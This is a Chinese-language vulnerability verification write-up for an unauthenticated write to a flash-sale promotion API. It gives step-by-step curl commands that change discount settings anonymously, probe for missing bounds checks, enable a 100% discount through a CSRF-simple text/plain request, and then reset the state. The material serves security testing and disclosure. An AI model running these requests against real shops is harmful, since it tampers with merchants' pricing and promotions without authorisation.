# POST /api/flash-sale 无鉴权写入（admin 级促销状态）

## 前置
- 零凭据：无需 Cookie / Authorization / Referer / CSRF token
- 目标 443 可达；建议 `curl -sS --http1.1`
- 遵守最小影响：只写一次、立刻回读、立刻复位

## Step 0 基线（同时证明读接口也是匿名的）
```bash
curl -sS https://<TARGET>/api/flash-sale
# 200 {"active":false,"discount_pct":15,"title":"...","remaining_seconds":0}
```

## Step 1 无凭据写入
```bash
curl -sS -X POST https://<TARGET>/api/flash-sale \
  -H 'Content-Type: application/json' \
  -d '{"active":false,"discount_pct":16,"duration_minutes":60}'
# 命中：200 {"success":true,"active":false}
```

## Step 2 回读确认落库（关键，否则可能只是回显）
```bash
curl -sS https://<TARGET>/api/flash-sale
# 200 {"active":false,"discount_pct":16,...,"remaining_seconds":3599}
```
`remaining_seconds` 变成 3599 是"真的写进了状态"的强证据。

## Step 3 类型 / 边界校验探测（写后立刻复位）
```bash
# discount_pct = -50 / 999999 / "100"(字符串)；duration_minutes = 999999
# 实测：全部被接受并原样回读，无类型与边界校验；
#       duration_minutes=999999 → remaining_seconds≈59999939（约 694 天）
```

## Step 4 CSRF-simple 跨站写入面
```bash
curl -sS -X POST https://<TARGET>/api/flash-sale \
  -H 'Content-Type: text/plain' \
  -d '{"active":true,"discount_pct":100,"duration_minutes":1}'
# 200 {"success":true,"active":true}
# 说明：无 CSRF token、无 Origin/Referer 校验；text/plain 属 CORS-simple 类型，第三方页面可直发
# 对照：form-urlencoded 反而 500（"Unexpected token 'a', \"active=fal\"... is not valid JSON"）
#       ⇒ 服务端只要求 body 是 JSON 文本，不限 Content-Type
```

## Step 5 阴性对照（证明是路由级漏鉴权，而非全站无鉴权）
```bash
curl -s -o /dev/null -w '%{http_code}\n' https://<TARGET>/api/admin/orders    # 401
curl -s -o /dev/null -w '%{http_code}\n' https://<TARGET>/api/admin/hsc-sync  # 401
curl -s https://<TARGET>/api/admin/auth                                       # 200 {"authenticated":false}
```

## Step 6 复位
```bash
curl -sS -X POST https://<TARGET>/api/flash-sale -H 'Content-Type: application/json' \
  -d '{"active":false,"discount_pct":15,"duration_minutes":60}'
```

## 前端调用面（界定影响半径）
- 只有 admin chunk（如 app_admin_page-*.js）里出现 `fetch("/api/flash-sale",{method:"POST",...,body:JSON.stringify({active:!e.flashSaleActive,discount_pct:15,duration_minutes:60})})`
- checkout / layout chunk 与首页 HTML 都不读取该状态
- ⇒ 影响是"任何匿名者可改全站促销开关与折扣百分比"，属于运营状态篡改；要升级为"改价/零元下单"还需结合结算层是否直接采信该状态（本目标未成立）

## 判据
- 成立：POST 无任何凭据 → 200 `success:true`，且 GET 回读值确实变化
- 不成立：401/403；或 200 但回读不变（响应缓存 / 影子写 / 写到了只读副本）

## 失败常见原因
1. 只在浏览器前端点：SPA 可能本地兜底渲染，必须 curl 直发看服务端回执。
2. 只发 POST 不回读：无法区分"真实落库"与"日志/回显"。
3. 站点 WAF 对 text/plain 有规则：先用 application/json 确认主判据，再单独试 CSRF-simple。
4. 路径写错（/api/flashsale、/api/promotions/flash-sale）：先从前端 chunk grep 真实路径。